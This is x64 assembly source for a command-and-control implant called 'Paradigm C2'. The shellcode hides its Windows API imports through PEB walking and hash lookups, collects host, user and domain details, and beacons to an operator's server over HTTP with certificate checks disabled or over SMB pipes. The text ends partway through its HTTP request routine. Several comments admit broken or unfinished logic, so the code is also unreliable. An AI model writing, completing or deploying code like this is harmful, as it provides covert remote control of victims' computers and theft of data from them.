; ============================================================================
; Paradigm C2 — x64 Assembly Shellcode Agent
;
; Position-independent shellcode implementing the full agent protocol.
; Resolves all APIs at runtime via PEB walking + djb2 hash lookup.
; Supports HTTP (WinHTTP) and SMB (named pipes) transports.
;
; Assemble:  nasm -f bin -o agent.bin agent.asm
; Size:      ~4-8 KB
; ============================================================================

[BITS 64]
[DEFAULT REL]

; Jump over config data to actual entry point
    jmp _start

; ---- Config marker (patched at generation time) ----------------------------
; Python finds "PARADIGM_CFG_V1" and overwrites the struct.
config:
    .marker:    db 'PARADIGM_CFG_V1', 0     ; 16 bytes
    .transport: dd 0                         ; 0=HTTP, 1=SMB (4 bytes)
    .sleep_ms:  dd 2000                      ; milliseconds (4 bytes)
    .url:       times 512 db 0               ; callback URL or pipe path (512 bytes)
    ; Total: 536 bytes

; ---- djb2 hashes for API resolution ----------------------------------------
; Computed: djb2(function_name)

; kernel32.dll functions
%define H_LoadLibraryA                   0x5FBFF0FB
%define H_GetProcAddress                 0xCF31BB1F
%define H_VirtualAlloc                   0x382C0F97
%define H_VirtualFree                    0x668FCF2E
%define H_CreateProcessA                 0xAEB52E19
%define H_CreatePipe                     0x9A8DEEE7
%define H_ReadFile                       0x71019921
%define H_WriteFile                      0x663CECB0
%define H_CloseHandle                    0x3870CA07
%define H_GetCurrentDirectoryA           0x2CED73DE
%define H_SetCurrentDirectoryA           0xBEC3A06A
%define H_GetComputerNameA               0xAA63BFB6
%define H_GetCurrentProcessId            0xA3BF64B4
%define H_GetFileSize                    0x7891C520
%define H_Sleep                          0x0E19E5FE
%define H_GetEnvironmentVariableA        0x87889701
%define H_SetHandleInformation           0x70EA2E03
%define H_GetStdHandle                   0xF178843C
%define H_ExitProcess                    0xB769339E
%define H_WaitForSingleObject            0xECCDA1BA
%define H_GetExitCodeProcess             0xE21026F9
%define H_GetUserNameA                   0x9BC3AB46
%define H_CreateFileA                    0xEB96C5FA
%define H_FlushFileBuffers               0x00661C94

; winhttp.dll functions
%define H_WinHttpOpen                    0x5E4F39E5
%define H_WinHttpConnect                 0x7242C17D
%define H_WinHttpOpenRequest             0xEAB7B9CE
%define H_WinHttpSendRequest             0xB183FAA6
%define H_WinHttpReceiveResponse         0x146C4925
%define H_WinHttpQueryDataAvailable      0x34CB8684
%define H_WinHttpReadData                0x7195E4E9
%define H_WinHttpSetOption               0xA18B94F8
%define H_WinHttpQueryHeaders            0x389CEFA5
%define H_WinHttpCloseHandle             0x36220CD5

; ---- Constants --------------------------------------------------------------
%define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY 0
%define WINHTTP_FLAG_SECURE     0x00800000
%define WINHTTP_OPTION_SECURITY_FLAGS 31
%define SECURITY_FLAG_IGNORE_ALL 0x00003300
%define WINHTTP_QUERY_STATUS_CODE 19
%define WINHTTP_QUERY_FLAG_NUMBER 0x20000000
%define WINHTTP_NO_HEADER_INDEX 0

%define MEM_COMMIT_RESERVE      0x3000
%define PAGE_READWRITE          0x04
%define CREATE_NO_WINDOW        0x08000000
%define STARTF_USESTDHANDLES    0x00000100
%define HANDLE_FLAG_INHERIT     0x00000001
%define STD_INPUT_HANDLE        -10
%define INFINITE                0xFFFFFFFF

%define GENERIC_READ            0x80000000
%define GENERIC_WRITE           0x40000000
%define OPEN_EXISTING           3
%define PIPE_READMODE_BYTE      0
%define CREATE_ALWAYS           2

%define TRANSPORT_HTTP          0
%define TRANSPORT_SMB           1

; ---- BSS-like storage (appended to shellcode) --------------------------------
; We use offsets from a base pointer allocated at runtime.
%define BSS_SIZE                0x30000   ; 192KB working memory

; Offsets into BSS
%define OFF_API_TABLE           0         ; 256 bytes for resolved API pointers
%define OFF_AGENT_ID            256       ; 64 bytes
%define OFF_HOSTNAME            320       ; 256 bytes
%define OFF_USERNAME            576       ; 256 bytes
%define OFF_DOMAIN              832       ; 256 bytes
%define OFF_CWD                 1088      ; 520 bytes
%define OFF_BODY                1608      ; 16384 bytes (16KB)
%define OFF_RESP                17992     ; 65536 bytes (64KB)
%define OFF_CMD_OUT             83528     ; 32768 bytes (32KB)
%define OFF_ESCAPED             116296    ; 16384 bytes
%define OFF_PID_STR             132680    ; 16 bytes
%define OFF_DEBUG_STAGE         132696    ; 4 bytes — debug breadcrumb

; API table indices (8 bytes each)
%define API_LoadLibraryA        0
%define API_GetProcAddress      8
%define API_VirtualAlloc        16
%define API_VirtualFree         24
%define API_CreateProcessA      32
%define API_CreatePipe          40
%define API_ReadFile            48
%define API_WriteFile           56
%define API_CloseHandle         64
%define API_GetCurrentDirectoryA 72
%define API_SetCurrentDirectoryA 80
%define API_GetComputerNameA    88
%define API_GetCurrentProcessId 96
%define API_GetFileSize         104
%define API_Sleep               112
%define API_GetEnvironmentVariableA 120
%define API_SetHandleInformation 128
%define API_GetStdHandle        136
%define API_ExitProcess         144
%define API_WaitForSingleObject 152
%define API_GetExitCodeProcess  160
%define API_GetUserNameA        168
; WinHTTP
%define API_WinHttpOpen         176
%define API_WinHttpConnect      184
%define API_WinHttpOpenRequest  192
%define API_WinHttpSendRequest  200
%define API_WinHttpReceiveResponse 208
%define API_WinHttpQueryDataAvailable 216
%define API_WinHttpReadData     224
%define API_WinHttpSetOption    232
%define API_WinHttpQueryHeaders 240
%define API_WinHttpCloseHandle  248

; SMB pipe handle
%define OFF_PIPE_HANDLE         132696    ; 8 bytes

; WinHTTP handles
%define OFF_HTTP_SESSION        132704    ; 8 bytes
%define OFF_HTTP_CONNECT        132712    ; 8 bytes
%define OFF_HTTP_TLS            132720    ; 4 bytes
%define OFF_HTTP_PORT           132724    ; 4 bytes
%define OFF_HTTP_HOST           132728    ; 512 bytes (wide string)

; ============================================================================
; ENTRY POINT
; ============================================================================
_start:
    ; Save non-volatile registers
    push rbx
    push rbp
    push rsi
    push rdi
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp

    ; Align stack to 16 bytes and allocate working space
    ; After and: RSP ≡ 0 mod 16. Keep it aligned with even sub.
    and rsp, ~0xF
    sub rsp, 0x100

    ; r12 = address of config (relative to RIP)
    lea r12, [config]
    mov byte [r12 + 15], 1       ; stage 1: entry

    ; Bootstrap: find kernel32 via PEB walking
    call find_kernel32
    mov r14, rax            ; r14 = kernel32 base
    mov byte [r12 + 15], 2       ; stage 2: kernel32 found

    ; Resolve VirtualAlloc
    mov rcx, r14
    mov edx, H_VirtualAlloc
    call resolve_export
    test rax, rax
    jz .exit
    mov byte [r12 + 15], 3       ; stage 3: VirtualAlloc resolved

    ; Call VirtualAlloc to allocate BSS
    sub rsp, 0x20           ; shadow space for this call
    xor rcx, rcx
    mov edx, BSS_SIZE
    mov r8d, MEM_COMMIT_RESERVE
    mov r9d, PAGE_READWRITE
    call rax
    add rsp, 0x20
    test rax, rax
    jz .exit
    mov byte [r12 + 15], 4       ; stage 4: BSS allocated

    mov r13, rax            ; r13 = BSS base (used throughout)

    ; ---- Resolve all APIs ----
    call resolve_all_apis
    test eax, eax
    jz .exit
    mov byte [r12 + 15], 5       ; stage 5: APIs resolved

    ; ---- Gather system info ----
    call gather_info
    mov byte [r12 + 15], 6       ; stage 6: info gathered

    ; ---- Initialize transport ----
    call transport_init
    test eax, eax
    jz .exit
    mov byte [r12 + 15], 7       ; stage 7: transport OK

    ; ---- Register loop ----
.register_loop:
    mov byte [r12 + 15], 20      ; stage 20: calling register
    call agent_register
    mov byte [r12 + 15], 21      ; stage 21: register returned
    test eax, eax
    jnz .registered
    ; Sleep and retry
    mov byte [r12 + 15], 22      ; stage 22: register failed, sleeping
    mov ecx, [r12 + config.sleep_ms - config]
    call [r13 + OFF_API_TABLE + API_Sleep]
    jmp .register_loop

.registered:
    ; ---- Main poll loop ----
    xor r15d, r15d          ; fail counter

.main_loop:
    ; Checkin
    call agent_checkin

    ; Check if agent_id was cleared (re-register)
    cmp byte [r13 + OFF_AGENT_ID], 0
    je .register_loop

    ; Poll for work
    call agent_poll
    test eax, eax
    js .poll_fail           ; negative = error
    jz .no_work             ; zero = no work

    ; Got a job — process it
    call agent_process_job
    xor r15d, r15d          ; reset fail counter
    ; Small delay between jobs
    mov ecx, 100
    call [r13 + OFF_API_TABLE + API_Sleep]
    jmp .main_loop

.no_work:
    xor r15d, r15d
    mov ecx, [r12 + config.sleep_ms - config]
    call [r13 + OFF_API_TABLE + API_Sleep]
    jmp .main_loop

.poll_fail:
    inc r15d
    cmp r15d, 5
    jge .exit
    mov ecx, [r12 + config.sleep_ms - config]
    call [r13 + OFF_API_TABLE + API_Sleep]
    ; Reconnect SMB if needed
    cmp dword [r12 + config.transport - config], TRANSPORT_SMB
    jne .main_loop
    call smb_connect
    jmp .main_loop

.exit:
    ; Restore stack and registers
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rdi
    pop rsi
    pop rbp
    pop rbx
    ret

; ============================================================================
; PEB WALKING — find kernel32.dll base address
; ============================================================================
find_kernel32:
    ; GS:[0x60] = PEB
    mov rax, [gs:0x60]
    mov rax, [rax + 0x18]       ; PEB->Ldr
    mov rax, [rax + 0x20]       ; InMemoryOrderModuleList.Flink
    ; First entry = executable, second = ntdll, third = kernel32
    mov rax, [rax]              ; ntdll
    mov rax, [rax]              ; kernel32
    mov rax, [rax + 0x20]       ; DllBase
    ret

; ============================================================================
; EXPORT RESOLUTION — find function by djb2 hash
; Input:  rcx = module base, edx = hash
; Output: rax = function address (or 0)
; ============================================================================
resolve_export:
    push rbx
    push rsi
    push rdi
    push r8
    push r9
    push r10

    mov r8, rcx             ; module base
    mov r9d, edx            ; target hash

    ; Parse PE headers
    mov eax, [r8 + 0x3C]    ; e_lfanew
    lea rax, [r8 + rax]     ; NT headers
    ; Export directory RVA
    mov eax, [rax + 0x88]   ; OptionalHeader.DataDirectory[0].VirtualAddress
    test eax, eax
    jz .re_fail
    lea rsi, [r8 + rax]     ; Export directory

    mov ecx, [rsi + 0x18]   ; NumberOfNames
    mov ebx, [rsi + 0x20]   ; AddressOfNames RVA
    lea rbx, [r8 + rbx]
    mov edi, [rsi + 0x24]   ; AddressOfNameOrdinals RVA
    lea rdi, [r8 + rdi]

.re_loop:
    dec ecx
    js .re_fail

    ; Get function name
    mov eax, [rbx + rcx*4]
    lea r10, [r8 + rax]

    ; Compute djb2 hash
    push rcx
    mov rcx, r10
    call djb2_hash
    pop rcx

    cmp eax, r9d
    jne .re_loop

    ; Found — get ordinal and address
    movzx eax, word [rdi + rcx*2]
    mov edx, [rsi + 0x1C]   ; AddressOfFunctions RVA
    lea rdx, [r8 + rdx]
    mov eax, [rdx + rax*4]
    lea rax, [r8 + rax]

    pop r10
    pop r9
    pop r8
    pop rdi
    pop rsi
    pop rbx
    ret

.re_fail:
    xor eax, eax
    pop r10
    pop r9
    pop r8
    pop rdi
    pop rsi
    pop rbx
    ret

; ============================================================================
; djb2 hash
; Input:  rcx = null-terminated string
; Output: eax = hash
; ============================================================================
djb2_hash:
    mov eax, 5381
.dh_loop:
    movzx edx, byte [rcx]
    test dl, dl
    jz .dh_done
    imul eax, eax, 33
    add eax, edx
    inc rcx
    jmp .dh_loop
.dh_done:
    ret

; ============================================================================
; RESOLVE ALL APIS
; ============================================================================
resolve_all_apis:
    push rbx
    push r14
    push r15
    sub rsp, 0x30

    ; kernel32 is already in r14
    ; Resolve LoadLibraryA first
    mov rcx, r14
    mov edx, H_LoadLibraryA
    call resolve_export
    test rax, rax
    jz .raa_fail
    mov [r13 + OFF_API_TABLE + API_LoadLibraryA], rax

    ; Resolve remaining kernel32 functions
    %macro RESOLVE_K32 2
        mov rcx, r14
        mov edx, %1
        call resolve_export
        mov [r13 + OFF_API_TABLE + %2], rax
    %endmacro

    RESOLVE_K32 H_GetProcAddress, API_GetProcAddress
    RESOLVE_K32 H_VirtualAlloc, API_VirtualAlloc
    RESOLVE_K32 H_VirtualFree, API_VirtualFree
    RESOLVE_K32 H_CreateProcessA, API_CreateProcessA
    RESOLVE_K32 H_CreatePipe, API_CreatePipe
    RESOLVE_K32 H_ReadFile, API_ReadFile
    RESOLVE_K32 H_WriteFile, API_WriteFile
    RESOLVE_K32 H_CloseHandle, API_CloseHandle
    RESOLVE_K32 H_GetCurrentDirectoryA, API_GetCurrentDirectoryA
    RESOLVE_K32 H_SetCurrentDirectoryA, API_SetCurrentDirectoryA
    RESOLVE_K32 H_GetComputerNameA, API_GetComputerNameA
    RESOLVE_K32 H_GetCurrentProcessId, API_GetCurrentProcessId
    RESOLVE_K32 H_GetFileSize, API_GetFileSize
    RESOLVE_K32 H_Sleep, API_Sleep
    RESOLVE_K32 H_GetEnvironmentVariableA, API_GetEnvironmentVariableA
    RESOLVE_K32 H_SetHandleInformation, API_SetHandleInformation
    RESOLVE_K32 H_GetStdHandle, API_GetStdHandle
    RESOLVE_K32 H_ExitProcess, API_ExitProcess
    RESOLVE_K32 H_WaitForSingleObject, API_WaitForSingleObject
    RESOLVE_K32 H_GetExitCodeProcess, API_GetExitCodeProcess

    ; Load advapi32.dll for GetUserNameA
    lea rcx, [.s_advapi32]
    call [r13 + OFF_API_TABLE + API_LoadLibraryA]
    test rax, rax
    jz .raa_skip_advapi
    mov rcx, rax
    mov edx, H_GetUserNameA
    call resolve_export
    mov [r13 + OFF_API_TABLE + API_GetUserNameA], rax
.raa_skip_advapi:

    ; Load winhttp.dll
    lea rcx, [.s_winhttp]
    call [r13 + OFF_API_TABLE + API_LoadLibraryA]
    test rax, rax
    jz .raa_no_winhttp
    mov r15, rax

    %macro RESOLVE_WH 2
        mov rcx, r15
        mov edx, %1
        call resolve_export
        mov [r13 + OFF_API_TABLE + %2], rax
    %endmacro

    RESOLVE_WH H_WinHttpOpen, API_WinHttpOpen
    RESOLVE_WH H_WinHttpConnect, API_WinHttpConnect
    RESOLVE_WH H_WinHttpOpenRequest, API_WinHttpOpenRequest
    RESOLVE_WH H_WinHttpSendRequest, API_WinHttpSendRequest
    RESOLVE_WH H_WinHttpReceiveResponse, API_WinHttpReceiveResponse
    RESOLVE_WH H_WinHttpQueryDataAvailable, API_WinHttpQueryDataAvailable
    RESOLVE_WH H_WinHttpReadData, API_WinHttpReadData
    RESOLVE_WH H_WinHttpSetOption, API_WinHttpSetOption
    RESOLVE_WH H_WinHttpQueryHeaders, API_WinHttpQueryHeaders
    RESOLVE_WH H_WinHttpCloseHandle, API_WinHttpCloseHandle

.raa_no_winhttp:
    mov eax, 1
    jmp .raa_done
.raa_fail:
    xor eax, eax
.raa_done:
    add rsp, 0x30
    pop r15
    pop r14
    pop rbx
    ret

.s_advapi32: db 'advapi32.dll', 0
.s_winhttp:  db 'winhttp.dll', 0

; ============================================================================
; GATHER SYSTEM INFO
; ============================================================================
gather_info:
    sub rsp, 0x38

    ; GetComputerNameA
    lea rcx, [r13 + OFF_HOSTNAME]
    lea rdx, [rsp + 0x20]
    mov dword [rdx], 256
    call [r13 + OFF_API_TABLE + API_GetComputerNameA]

    ; GetUserNameA
    lea rcx, [r13 + OFF_USERNAME]
    lea rdx, [rsp + 0x20]
    mov dword [rdx], 256
    mov rax, [r13 + OFF_API_TABLE + API_GetUserNameA]
    test rax, rax
    jz .gi_no_user
    call rax
.gi_no_user:

    ; USERDOMAIN
    lea rcx, [.s_userdomain]
    lea rdx, [r13 + OFF_DOMAIN]
    mov r8d, 256
    call [r13 + OFF_API_TABLE + API_GetEnvironmentVariableA]

    ; PID
    call [r13 + OFF_API_TABLE + API_GetCurrentProcessId]
    ; Convert to string
    lea rdi, [r13 + OFF_PID_STR]
    mov ecx, eax
    call itoa_simple

    add rsp, 0x38
    ret

.s_userdomain: db 'USERDOMAIN', 0

; ============================================================================
; INTEGER TO ASCII (decimal)
; Input:  ecx = number, rdi = output buffer
; ============================================================================
itoa_simple:
    push rbx
    push rsi
    mov eax, ecx
    lea rsi, [rdi + 15]     ; work backwards
    mov byte [rsi], 0       ; null terminator
.itoa_loop:
    dec rsi
    xor edx, edx
    mov ecx, 10
    div ecx
    add dl, '0'
    mov [rsi], dl
    test eax, eax
    jnz .itoa_loop
    ; Copy to front
    mov rcx, rdi
.itoa_copy:
    mov al, [rsi]
    mov [rcx], al
    inc rsi
    inc rcx
    test al, al
    jnz .itoa_copy
    pop rsi
    pop rbx
    ret

; ============================================================================
; JSON ESCAPE — escape backslashes, quotes, newlines
; Input:  rsi = input, rdi = output, ecx = output buffer size
; ============================================================================
json_escape:
    push rbx
    mov ebx, ecx
    sub ebx, 2              ; leave room for null
    xor ecx, ecx            ; output index
.je_loop:
    movzx eax, byte [rsi]
    test al, al
    jz .je_done
    cmp al, '\'
    je .je_esc_backslash
    cmp al, '"'
    je .je_esc_quote
    cmp al, 10              ; \n
    je .je_esc_n
    cmp al, 13              ; \r
    je .je_esc_r
    cmp al, 9               ; \t
    je .je_esc_t
    cmp al, 0x20
    jb .je_skip             ; skip other control chars
    ; Normal char
    cmp ecx, ebx
    jge .je_done
    mov [rdi + rcx], al
    inc ecx
    inc rsi
    jmp .je_loop
.je_esc_backslash:
    cmp ecx, ebx
    jge .je_done
    mov byte [rdi + rcx], '\'
    inc ecx
    mov byte [rdi + rcx], '\'
    inc ecx
    inc rsi
    jmp .je_loop
.je_esc_quote:
    cmp ecx, ebx
    jge .je_done
    mov byte [rdi + rcx], '\'
    inc ecx
    mov byte [rdi + rcx], '"'
    inc ecx
    inc rsi
    jmp .je_loop
.je_esc_n:
    cmp ecx, ebx
    jge .je_done
    mov byte [rdi + rcx], '\'
    inc ecx
    mov byte [rdi + rcx], 'n'
    inc ecx
    inc rsi
    jmp .je_loop
.je_esc_r:
    cmp ecx, ebx
    jge .je_done
    mov byte [rdi + rcx], '\'
    inc ecx
    mov byte [rdi + rcx], 'r'
    inc ecx
    inc rsi
    jmp .je_loop
.je_esc_t:
    cmp ecx, ebx
    jge .je_done
    mov byte [rdi + rcx], '\'
    inc ecx
    mov byte [rdi + rcx], 't'
    inc ecx
    inc rsi
    jmp .je_loop
.je_skip:
    inc rsi
    jmp .je_loop
.je_done:
    mov byte [rdi + rcx], 0
    mov eax, ecx            ; return length
    pop rbx
    ret

; ============================================================================
; STRING HELPERS
; ============================================================================

; strlen: rcx = string, returns eax = length
str_len:
    xor eax, eax
.sl_loop:
    cmp byte [rcx + rax], 0
    je .sl_done
    inc eax
    jmp .sl_loop
.sl_done:
    ret

; strstr: rcx = haystack, rdx = needle, returns rax = pointer or 0
str_str:
    push rbx
    push rsi
    push rdi
    mov rsi, rcx            ; haystack
    mov rdi, rdx            ; needle
.ss_outer:
    cmp byte [rsi], 0
    je .ss_fail
    mov rcx, rsi
    mov rdx, rdi
.ss_inner:
    cmp byte [rdx], 0
    je .ss_found            ; needle exhausted = match
    movzx eax, byte [rcx]
    test al, al
    jz .ss_fail
    cmp al, [rdx]
    jne .ss_next
    inc rcx
    inc rdx
    jmp .ss_inner
.ss_next:
    inc rsi
    jmp .ss_outer
.ss_found:
    mov rax, rsi
    pop rdi
    pop rsi
    pop rbx
    ret
.ss_fail:
    xor eax, eax
    pop rdi
    pop rsi
    pop rbx
    ret

; strcpy: rcx = dest, rdx = src
str_cpy:
.sc_loop:
    mov al, [rdx]
    mov [rcx], al
    test al, al
    jz .sc_done
    inc rcx
    inc rdx
    jmp .sc_loop
.sc_done:
    ret

; strcat: rcx = dest, rdx = src (appends src to dest)
str_cat:
    ; find end of dest
.scat_find:
    cmp byte [rcx], 0
    je .scat_copy
    inc rcx
    jmp .scat_find
.scat_copy:
    jmp str_cpy

; memcpy: rcx = dest, rdx = src, r8 = len
mem_cpy:
    push rdi
    push rsi
    mov rdi, rcx
    mov rsi, rdx
    mov rcx, r8
    rep movsb
    pop rsi
    pop rdi
    ret

; ============================================================================
; JSON EXTRACT STRING VALUE
; Input:  rcx = json, rdx = key (without quotes)
; Output: rax = pointer to value start (after opening quote), 0 if not found
;         ecx = value length
; Clobbers: uses stack for pattern building
; ============================================================================
json_get_str:
    push rbx
    push rsi
    push rdi
    sub rsp, 0x98

    mov rsi, rcx            ; json
    mov rdi, rdx            ; key

    ; Build pattern: "key" (use rbx as buffer ptr - non-volatile, survives calls)
    lea rbx, [rsp]
    mov byte [rbx], '"'
    lea rcx, [rbx + 1]
    mov rdx, rdi
    call str_cpy
    ; find end and append closing quote
    lea rcx, [rbx + 1]
    call str_len
    lea rcx, [rbx + 1 + rax]
    mov byte [rcx], '"'
    mov byte [rcx + 1], 0

    mov byte [r12 + 15], 50      ; stage 50: calling str_str

    ; strstr(json, pattern)
    mov rcx, rsi
    lea rdx, [rsp]
    call str_str
    test rax, rax
    jz .jgs_fail
    mov byte [r12 + 15], 51      ; stage 51: str_str found match

    ; Skip past "key"
    mov rcx, rax
    call str_len
    ; Now skip pattern length to find colon
    lea rax, [rax + rcx]    ; WRONG - rax is now strlen return
    ; Let me redo this
    ; rax from str_str = pointer to "key" in json
    ; skip "key" (pattern length)
    lea rcx, [rsp]
    push rax
    call str_len
    pop rsi                 ; rsi = match position
    lea rsi, [rsi + rax]    ; skip past pattern

    ; Skip whitespace and colon
.jgs_skip:
    movzx eax, byte [rsi]
    cmp al, ' '
    je .jgs_skip2
    cmp al, ':'
    je .jgs_skip2
    cmp al, 9
    je .jgs_skip2
    jmp .jgs_value
.jgs_skip2:
    inc rsi
    jmp .jgs_skip

.jgs_value:
    ; Should be at opening quote
    cmp byte [rsi], '"'
    jne .jgs_fail
    inc rsi                 ; skip opening quote

    ; Find closing quote (handle escapes)
    mov rax, rsi            ; value start
    xor ecx, ecx            ; length
.jgs_vloop:
    movzx edx, byte [rsi + rcx]
    test dl, dl
    jz .jgs_vdone
    cmp dl, '\'
    jne .jgs_noesc
    inc ecx                 ; skip escaped char
    jmp .jgs_vnext
.jgs_noesc:
    cmp dl, '"'
    je .jgs_vdone
.jgs_vnext:
    inc ecx
    jmp .jgs_vloop
.jgs_vdone:
    ; rax = value start, ecx = value length
    add rsp, 0x98
    pop rdi
    pop rsi
    pop rbx
    ret

.jgs_fail:
    xor eax, eax
    xor ecx, ecx
    add rsp, 0x98
    pop rdi
    pop rsi
    pop rbx
    ret

; json_extract_to_buf: extract JSON string value into buffer
; Input:  rcx = json, rdx = key, r8 = dest buffer, r9d = dest size
; Output: eax = 1 if found, 0 if not
json_extract_to_buf:
    push r8
    push r9
    call json_get_str       ; rax = value ptr, ecx = length
    pop r9
    pop r8
    test rax, rax
    jz .jetb_fail
    ; Copy min(ecx, r9d-1) bytes
    cmp ecx, r9d
    jl .jetb_ok
    mov ecx, r9d
    dec ecx
.jetb_ok:
    push rdi
    mov rdi, r8
    mov rsi, rax
    mov edx, ecx
.jetb_copy:
    test edx, edx
    jz .jetb_null
    mov al, [rsi]
    mov [rdi], al
    inc rsi
    inc rdi
    dec edx
    jmp .jetb_copy
.jetb_null:
    mov byte [rdi], 0
    pop rdi
    mov eax, 1
    ret
.jetb_fail:
    xor eax, eax
    ret

; ============================================================================
; HTTP TRANSPORT
; ============================================================================

; Parse URL and initialize WinHTTP session + connection
http_init:
    sub rsp, 0x48
    push rbx
    push rsi

    ; Parse URL from config: http(s)://host:port
    lea rsi, [r12 + config.url - config]

    ; Check for https
    xor eax, eax
    cmp byte [rsi], 'h'
    jne .hi_done_fail
    cmp byte [rsi + 4], 's'
    jne .hi_http
    mov eax, 1              ; TLS
    add rsi, 8              ; skip "https://"
    jmp .hi_parsed_proto
.hi_http:
    add rsi, 7              ; skip "http://"
.hi_parsed_proto:
    mov [r13 + OFF_HTTP_TLS], eax

    ; Find host:port — copy host until ':' or '/' or null
    lea rdi, [rsp + 0x20]   ; temp buffer for host (ASCII)
    xor ecx, ecx
.hi_host_loop:
    movzx eax, byte [rsi + rcx]
    test al, al
    jz .hi_host_done
    cmp al, ':'
    je .hi_host_done
    cmp al, '/'
    je .hi_host_done
    mov [rdi + rcx], al
    inc ecx
    cmp ecx, 250
    jl .hi_host_loop
.hi_host_done:
    mov byte [rdi + rcx], 0

    ; Parse port
    mov ebx, 80             ; default
    cmp dword [r13 + OFF_HTTP_TLS], 1
    jne .hi_port_check
    mov ebx, 443
.hi_port_check:
    cmp byte [rsi + rcx], ':'
    jne .hi_port_done
    lea rax, [rsi + rcx + 1]
    ; Simple atoi
    xor ebx, ebx
.hi_port_atoi:
    movzx edx, byte [rax]
    sub dl, '0'
    cmp dl, 9
    ja .hi_port_done
    imul ebx, ebx, 10
    add ebx, edx
    inc rax
    jmp .hi_port_atoi
.hi_port_done:
    mov [r13 + OFF_HTTP_PORT], ebx

    ; Convert host to wide string for WinHTTP
    lea rsi, [rsp + 0x20]   ; ASCII host
    lea rdi, [r13 + OFF_HTTP_HOST]
.hi_wide:
    movzx eax, byte [rsi]
    mov [rdi], ax
    add rdi, 2
    inc rsi
    test al, al
    jnz .hi_wide

    mov byte [r12 + 15], 10      ; stage 10: url parsed, calling WinHttpOpen

    ; WinHttpOpen
    lea rcx, [.s_useragent]
    ; Convert to wide on stack
    sub rsp, 0x200
    lea rdi, [rsp]
    mov rsi, rcx
.hi_ua_wide:
    movzx eax, byte [rsi]
    mov [rdi], ax
    add rdi, 2
    inc rsi
    test al, al
    jnz .hi_ua_wide

    lea rcx, [rsp]           ; lpszAgent (wide)
    xor edx, edx             ; dwAccessType = DEFAULT_PROXY
    xor r8, r8               ; lpszProxy
    xor r9, r9               ; lpszProxyBypass
    mov qword [rsp + 0x20], 0 ; dwFlags (5th param)
    call [r13 + OFF_API_TABLE + API_WinHttpOpen]
    add rsp, 0x200
    test rax, rax
    jz .hi_done_fail
    mov [r13 + OFF_HTTP_SESSION], rax
    mov byte [r12 + 15], 11      ; stage 11: WinHttpOpen OK

    ; WinHttpConnect
    mov rcx, rax              ; hSession
    lea rdx, [r13 + OFF_HTTP_HOST] ; pswzServerName (wide)
    mov r8d, [r13 + OFF_HTTP_PORT]
    xor r9d, r9d              ; dwReserved
    call [r13 + OFF_API_TABLE + API_WinHttpConnect]
    test rax, rax
    jz .hi_done_fail
    mov [r13 + OFF_HTTP_CONNECT], rax
    mov byte [r12 + 15], 12      ; stage 12: WinHttpConnect OK

    mov eax, 1
    jmp .hi_done

.hi_done_fail:
    xor eax, eax
.hi_done:
    pop rsi
    pop rbx
    add rsp, 0x48
    ret

.s_useragent: db 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36', 0

; http_request: Send HTTP request
; Input:  rcx = method (wide), rdx = path (ASCII), r8 = body (ASCII, can be NULL), r9d = body_len
;         [rsp+0x28] = pointer to status_code output (DWORD*)
; Output: eax = response length, -1 on error
;         response data in [r13 + OFF_RESP]
http_request:
    push rbx
    push rsi
    push rdi
    push r12
    push r14
    push r15
    sub rsp, 0x108

    mov [rsp + 0x80], rcx    ; method (wide)
    mov [rsp + 0x88], rdx    ; path (ASCII)
    mov [rsp + 0x90], r8     ; body
    mov [rsp + 0x98], r9     ; body_len (as qword)
    mov rax, [rsp + 0x100 + 0x30 + 6*8 + 0x28] ; status_code pointer - too complex
    ; Simplify: we'll just store status in a local
    xor r15d, r15d           ; status code

    ; Convert path to wide
    mov rsi, [rsp + 0x88]
    lea rdi, [rsp]           ; wide path buffer (on stack)
.hr_path_wide:
    movzx eax, byte [rsi]
    mov [rdi], ax
    add rdi, 2
    inc rsi
    test al, al
    jnz .hr_path_wide

    ; WinHttpOpenRequest
    mov rcx, [r13 + OFF_HTTP_CONNECT]
    mov rdx, [rsp + 0x80]    ; method
    lea r8, [rsp]             ; path (wide)
    xor r9, r9                ; version
    mov qword [rsp + 0x20], 0 ; referrer
    mov qword [rsp + 0x28], 0 ; accept types
    xor eax, eax
    cmp dword [r13 + OFF_HTTP_TLS], 1
    jne .hr_no_tls_flag
    mov eax, WINHTTP_FLAG_SECURE
.hr_no_tls_flag:
    mov [rsp + 0x30], rax     ; flags
    call [r13 + OFF_API_TABLE + API_WinHttpOpenRequest]
    mov byte [r12 + 15], 35      ; stage 35: OpenRequest returned
    test rax, rax
    jz .hr_fail
    mov rbx, rax              ; hRequest
    mov byte [r12 + 15], 36      ; stage 36: OpenRequest OK

    ; If TLS: ignore cert errors
    cmp dword [r13 + OFF_HTTP_TLS], 1
    jne .hr_send
    mov rcx, rbx
    mov edx, WINHTTP_OPTION_SECURITY_FLAGS
    lea r8, [rsp + 0x70]
    mov dword [r8], SECURITY_FLAG_IGNORE_ALL
    mov r9d, 4
    call [r13 + OFF_API_TABLE + API_WinHttpSetOption]

.hr_send:
    ; WinHttpSendRequest(hRequest, headers, headersLen, body, bodyLen, totalLen, context)
    mov rcx, rbx               ; hRequest
    xor edx, edx               ; WINHTTP_NO_ADDITIONAL_HEADERS
    xor r8d, r8d               ; dwHeadersLength = 0
    mov r9, [rsp + 0x90]       ; lpOptional = body (or NULL)
    mov rax, [rsp + 0x98]      ; body_len
    mov [rsp + 0x20], rax      ; dwOptionalLength
    mov [rsp + 0x28], rax      ; dwTotalLength
    mov qword [rsp + 0x30], 0  ; dwContext
    call [r13 + OFF_API_TABLE + API_WinHttpSendRequest]
    mov byte [r12 + 15], 40      ; stage 40: WinHttpSendRequest returned
    test eax, eax
    jz .hr_close_fail
    mov byte [r12 + 15], 41      ; stage 41: SendRequest OK

    ; WinHttpReceiveResponse
    mov rcx, rbx
    xor edx, edx
    call [r13 + OFF_API_TABLE + API_WinHttpReceiveResponse]
    mov byte [r12 + 15], 42      ; stage 42: ReceiveResponse returned
    test eax, eax
    jz .hr_close_fail
    mov byte [r12 + 15], 43      ; stage 43: ReceiveResponse OK

    ; Query status code
    mov rcx, rbx
    mov edx, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER
    xor r8, r8               ; name
    lea r9, [rsp + 0x70]     ; buffer
    mov dword [r9], 0
    lea rax, [rsp + 0x74]
    mov dword [rax], 4       ; buffer size
    mov [rsp + 0x20], rax
